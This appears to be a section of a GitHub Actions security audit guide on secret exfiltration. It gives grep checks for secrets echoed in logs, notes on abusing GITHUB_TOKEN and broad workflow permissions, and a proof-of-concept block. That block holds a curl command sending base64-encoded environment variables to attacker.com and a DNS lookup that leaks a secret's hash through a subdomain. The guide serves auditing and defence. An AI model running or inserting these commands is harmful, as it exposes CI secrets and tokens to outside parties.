## 4. SECRET EXFILTRATION

### Secrets That Appear in Logs
```bash
# Search for secrets echoed in run: blocks
grep -rn 'echo.*secrets\.' .github/workflows/
grep -rn 'cat.*secrets\.' .github/workflows/
grep -rn 'env.*secrets\.' .github/workflows/ | grep -v '^#'
```

### GITHUB_TOKEN Abuse
The auto-generated `GITHUB_TOKEN` can be used to:
- Push code to branches
- Create releases
- Read all private repo content
- Approve PRs (if permissions allow)

```yaml
# Check for overly broad permissions
permissions:
  contents: write    # ← Can push/delete code
  packages: write    # ← Can push malicious packages
  pull-requests: write
```

### PoC — Exfil via DNS
```bash
# In an injected run: block
curl "https://attacker.com/?d=$(printenv | base64 -w0)"
# Or via DNS (more stealthy)
nslookup "$(printenv SECRET | md5sum | cut -c1-20).attacker.com"
```

---

